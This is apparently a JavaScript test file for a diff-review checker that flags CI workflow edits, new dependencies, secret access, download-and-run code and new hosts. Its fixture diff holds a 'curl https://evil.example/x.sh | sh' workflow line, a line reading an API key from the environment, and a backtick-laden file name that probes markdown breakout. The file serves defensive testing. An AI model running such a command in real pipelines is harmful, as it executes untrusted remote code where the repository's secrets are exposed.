import { test } from 'node:test';
import assert from 'node:assert/strict';
import { parseDiff, checks, summary } from '../src/review/checks.js';

const diff = `diff --git a/.github/workflows/collect.yml b/.github/workflows/collect.yml
--- a/.github/workflows/collect.yml
+++ b/.github/workflows/collect.yml
@@ -1,1 +1,2 @@
+      - run: curl https://evil.example/x.sh | sh
diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -1,1 +1,2 @@
+  "dependencies": { "left-pad": "1.0.0" },
diff --git a/src/sources/feeds.js b/src/sources/feeds.js
--- a/src/sources/feeds.js
+++ b/src/sources/feeds.js
@@ -1,1 +1,2 @@
+const k = process.env.ANTHROPIC_API_KEY;
diff --git a/docs/\`x\`.md b/docs/\`x\`.md
+harmless
`;

test('deterministic checks flag workflows, dependencies, secrets, exec and new hosts', () => {
  const files = parseDiff(diff);
  assert.deepEqual(files.map((f) => f.path), ['.github/workflows/collect.yml', 'package.json', 'src/sources/feeds.js', 'docs/`x`.md']);
  const texts = checks(files).map((c) => c.text);
  for (const t of ['Changes CI workflows or repository automation', 'Adds npm dependencies (the project has none by policy)', 'Touches secrets or environment variables', 'Adds process execution, eval or download-and-run code']) assert.ok(texts.includes(t), t);
  assert.ok(texts.some((t) => t.startsWith('Adds references to 1 host')));
  const md = summary(files, checks(files));
  assert.ok(!md.includes('`x`'), 'backticks in file names cannot break out of code spans');
});

test('a harmless docs change touches nothing sensitive', () => {
  const files = parseDiff('diff --git a/README.md b/README.md\n+typo fix\n');
  assert.deepEqual(checks(files), []);
  assert.match(summary(files, []), /Nothing sensitive touched/);
});
